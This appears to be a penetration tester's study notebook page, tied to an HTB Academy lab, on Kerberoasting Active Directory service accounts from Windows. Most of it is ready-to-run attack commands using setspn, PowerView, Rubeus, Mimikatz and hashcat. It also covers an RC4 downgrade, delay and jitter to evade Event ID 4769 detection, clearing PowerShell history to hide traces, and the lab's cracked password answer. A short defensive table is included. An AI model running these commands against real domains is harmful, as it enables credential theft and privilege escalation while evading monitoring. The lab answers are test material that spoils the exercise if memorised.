# Kerberoasting from Windows — Active Directory Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You have a domain-joined Windows host, a compromised workstation, or a Windows attack host with valid domain credentials, and need to extract service account TGS tickets for offline cracking while leveraging native Windows capabilities.
>
> **FLOW:** ENUMERATE SPNs → REQUEST TGS TICKETS → EXTRACT HASHES → OFFLINE CRACKING → VALIDATE & PIVOT
>
> **PRIMARY CHECKS:** `setspn.exe -Q */*` → PowerView `Get-DomainUser * -spn` → `Rubeus.exe kerberoast`
>
> **GOAL:** Obtain cleartext passwords for highly privileged service accounts by exploiting Kerberos TGS ticket encryption, utilizing native Windows tools for stealth, memory manipulation, and advanced LDAP filtering.

---

## 🎯 OBJECTIVE

Execute Kerberoasting from a Windows context to extract Ticket-Granting Service (TGS) tickets for accounts with registered Service Principal Names (SPNs). Windows-based Kerberoasting offers distinct advantages: native tool integration for stealth, direct LSASS memory manipulation, and access to powerful frameworks like PowerView and Rubeus for advanced filtering and encryption type manipulation.

---

# 🔎 01 — DISCOVERY

## Automated (Frameworks)

```powershell
# PowerView: Enumerate all users with SPNs and their group memberships
Import-Module .\PowerView.ps1
Get-DomainUser * -spn | select samaccountname,serviceprincipalname,memberof

# Rubeus: Gather statistics without requesting tickets (OPSEC safe)
.\Rubeus.exe kerberoast /stats /nowrap
```

## Manual (Native Windows Tools)

```cmd
# Enumerate all SPNs in the domain using built-in setspn.exe
setspn.exe -Q */*

# Target specific service types or domains
setspn.exe -Q */MSSQL*
setspn.exe -T INLANEFREIGHT.LOCAL -Q */*
```

> [!CHECK]  
> **Key Indicators of High-Value Targets:**
> - **Service Types:** `MSSQLSvc/`, `backupjob/`, `sts/`, `TERMSRV/`, `vmware/`.
> - **Group Membership:** Look for `Domain Admins`, `Backup Operators`, or nested high-privilege groups in PowerView output.
> - **Encryption Types:** RC4 (Type 23) is fast to crack; AES (Types 17/18) is computationally expensive.
> - **Password Age:** Accounts with `PwdLastSet` years in the past are prime candidates.

---

# 🧭 02 — DECISION TREE

```text
                     WINDOWS DOMAIN CONTEXT OBTAINED
                          │
                          ▼
                 What is the primary engagement constraint?
                    │           │           │
                 STEALTH      BALANCE     SPEED/FEATURES
                    │           │           │
                    ▼           ▼           ▼
              Semi-Manual    PowerView     Rubeus
              (setspn +      (Get-Domain   (kerberoast
               .NET +         SPNTicket)    /ldapfilter)
               Mimikatz)          │           │
                    │             │           │
                    └──────┬──────┴─────┬─────┘
                           ▼            ▼
                 Extract TGS Ticket (RC4 vs AES)
                           │
                           ▼
                 Is AES enforced / RC4 disabled?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Use /tgtdeleg    Standard Hashcat
              (Downgrade to    Mode 13100 (RC4)
               RC4 if <2019)   
                    │                 │
                    └────────┬────────┘
                             ▼
                 Offline Cracking (Hashcat)
                             │
                             ▼
                 Validate & Lateral Movement
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Semi-Manual (High Stealth)

> [!WHEN]  
> External tools (Rubeus/PowerView) are blocked by AV/EDR, and you need to blend in with legitimate administrative activity using native binaries.

### EXPLOIT — .NET Ticket Request & Mimikatz Extraction
```powershell
# 1. Enumerate SPNs natively
setspn.exe -Q */*

# 2. Load .NET framework class and request TGS ticket (loads into LSASS memory)
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/DEV-PRE-SQL.inlanefreight.local:1433"

# 3. Extract tickets from memory using Mimikatz
mimikatz.exe
mimikatz # base64 /out:true
mimikatz # kerberos::list /export
```

### PROCESSING (Attacker Machine)
```bash
# Clean base64 blob, decode to .kirbi, and convert to Hashcat format
cat encoded_file | base64 -d > sqldev.kirbi
python2.7 kirbi2john.py sqldev.kirbi
sed 's/\$krb5tgs\$\(.*\):\(.*\)/\$krb5tgs\$23\$\*\1\*\$\2/' crack_file > sqldev_tgs_hashcat
```

---

## Attack Vector 2 — PowerView Automated

> [!WHEN]  
> You need a balance of speed and PowerShell integration without dropping heavy external binaries like Rubeus.

### EXPLOIT
```powershell
# Target specific user and get ticket directly in Hashcat format
Get-DomainUser -Identity sqldev | Get-DomainSPNTicket -Format Hashcat

# Export all tickets to CSV file for bulk cracking
Get-DomainUser * -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv .\ilfreight_tgs.csv -NoTypeInformation
```

---

## Attack Vector 3 — Rubeus (The Ultimate Tool)

> [!WHEN]  
> You need advanced LDAP filtering, statistical analysis, encryption manipulation, and rapid bulk extraction.

### EXPLOIT — Targeted & Filtered Extraction
```cmd
# Target accounts with admincount=1 (High-Privilege)
.\Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap

# Target specific organizational unit
.\Rubeus.exe kerberoast /ou:"OU=Service Accounts,OU=Corp,DC=INLANEFREIGHT,DC=LOCAL" /nowrap

# OPSEC-conscious: Filter out AES-enabled accounts to avoid slow cracks and alerts
.\Rubeus.exe kerberoast /rc4opsec /nowrap

# Stealth: Add delays and jitter to avoid Event ID 4769 spikes
.\Rubeus.exe kerberoast /delay:5000 /jitter:30 /nowrap

# Save all tickets to file
.\Rubeus.exe kerberoast /outfile:tickets.txt /nowrap
```

---

## Attack Vector 4 — Encryption Downgrade & Advanced Tactics

> [!WHEN]  
> The target account only supports AES (Types 17/18), making cracking prohibitively slow, or you need to use alternate credentials.

### EXPLOIT — Forcing RC4 (Type 23)
```cmd
# Force RC4 encryption using tgtdeleg technique (Works on Server 2016 and earlier)
.\Rubeus.exe kerberoast /user:testspn /tgtdeleg /nowrap

# Use alternate credentials for the attack
.\Rubeus.exe kerberoast /creduser:DOMAIN.FQDN\USER /credpassword:PASSWORD /nowrap
```

> [!WARNING]  
> **Windows Server 2019+ Limitation:** The `/tgtdeleg` downgrade attack **does not work** on Domain Controllers running Windows Server 2019 or newer. AES hashes (Modes 19600/19700) must be cracked, which requires massive GPU power and time.

---

# 🧪 04 — VERIFICATION (HTB Academy Lab Context)

### Lab Question 1: Name of the service account with SPN `vmware/inlanefreight.local`?
```powershell
# Native search with pattern matching
setspn.exe -Q */* | Select-String -Pattern "vmware/inlanefreight.local" -Context 1
```
> [!SUCCESS]  
> **Answer:** `svc_vmwaresso`

### Lab Question 2: Crack the password for this account.
```powershell
# 1. Extract with Rubeus
.\Rubeus.exe kerberoast /user:svc_vmwaresso /nowrap

# 2. Crack on attack machine
sudo hashcat -m 13100 -w 3 -O hash.txt /usr/share/wordlists/rockyou.txt
```
> [!SUCCESS]  
> **Answer:** `Virtual01` (RC4_HMAC_DEFAULT, Hashcat Mode 13100)

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Kerberoasting from Windows leaves artifacts in LSASS memory, PowerShell history, and Event Logs. Clean up to maintain OpSec.

### Operational Cleanup
```powershell
# 1. Clear PowerShell history
Remove-Item (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
Clear-History

# 2. Remove downloaded tools (Rubeus, PowerView) from disk
Remove-Item C:\Tools\Rubeus.exe -Force
Remove-Item C:\Tools\PowerView.ps1 -Force

# 3. Clear extracted ticket files
Remove-Item C:\temp\kerberoast\*.txt -Force
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
WINDOWS KERBEROASTING WORKFLOW
│
├── 1. ENUMERATE
│    ├── setspn.exe -Q */* (Stealthy)
│    └── Get-DomainUser * -spn (PowerView)
│
├── 2. ANALYZE
│    └── Rubeus.exe kerberoast /stats (Check RC4 vs AES)
│
├── 3. EXTRACT
│    ├── .NET + Mimikatz (High Stealth)
│    ├── PowerView Get-DomainSPNTicket (Balanced)
│    └── Rubeus /ldapfilter /tgtdeleg (Advanced)
│
├── 4. CRACK
│    ├── RC4 (Type 23) → Hashcat -m 13100 (Fast)
│    └── AES (Type 17/18) → Hashcat -m 19600/19700 (Slow)
│
└── 5. PIVOT
     └── CrackMapExec / Evil-WinRM with cracked creds
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Native SPN Enum** | `setspn.exe -Q */*` |
| **PowerView Enum** | `Get-DomainUser * -spn \| select samaccountname,serviceprincipalname` |
| **.NET Ticket Request** | `New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "SPN"` |
| **Mimikatz Extract** | `kerberos::list /export` |
| **Rubeus Stats** | `.\Rubeus.exe kerberoast /stats /nowrap` |
| **Rubeus High-Value** | `.\Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap` |
| **Rubeus OPSEC** | `.\Rubeus.exe kerberoast /rc4opsec /nowrap` |
| **Rubeus Downgrade** | `.\Rubeus.exe kerberoast /user:forend /tgtdeleg /nowrap` |
| **Rubeus Stealth** | `.\Rubeus.exe kerberoast /delay:5000 /jitter:30 /nowrap` |
| **Hashcat RC4** | `hashcat -m 13100 hash.txt rockyou.txt` |
| **Hashcat AES256** | `hashcat -m 19700 hash.txt rockyou.txt` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **TGS Ticket Requests** | **Event ID 4769**: Spike in requests from a single user. Look for `Ticket Encryption Type: 0x17` (RC4). | Monitor for anomalous 4769 spikes. Alert on RC4 requests if AES is enforced. |
| **Encryption Downgrade** | **Event ID 4769**: Request for RC4 (0x17) on an account configured for AES only. | Upgrade DCs to Server 2019+ (blocks `/tgtdeleg`). Disable RC4 in Group Policy. |
| **Tool Execution** | Sysmon Event ID 1: Execution of `Rubeus.exe`, `mimikatz.exe`, or suspicious `.NET` assembly loads. | Deploy EDR with AMSI integration. Block unsigned binaries. |
| **Weak Service Passwords** | Accounts with `PwdLastSet` > 365 days. | Use **Group Managed Service Accounts (gMSA)** with 240-byte auto-rotated passwords. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "Kerberos is broken."**
> 
> The vulnerability is **the intersection of legacy encryption support (RC4), human-assigned weak passwords for service accounts, and the protocol's design that allows any authenticated user to request a TGS ticket for any SPN.**

> [!TLDR]  
> **1. Enumerate SPNs → 2. Check Encryption Types (Stats) → 3. Extract Tickets (Rubeus/PowerView/.NET) → 4. Downgrade to RC4 if possible (`/tgtdeleg`) → 5. Crack Offline → 6. Validate.**

> [!WARNING]  
> **Encryption Type dictates your success.** RC4 (Type 23) cracks in seconds. AES256 (Type 18) can take days or weeks on standard hardware. Always check `msDS-SupportedEncryptionTypes` and attempt `/tgtdeleg` to force RC4, but remember this fails on Windows Server 2019 Domain Controllers. Use `/delay` and `/jitter` in Rubeus to avoid triggering behavioral alerts on Event ID 4769.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🐈 09_Hashcat]] · [[🔄 20_DCSync]] · [[🩸 12_BloodHound]] · [[🎟️ 14_Pass_The_Ticket]]
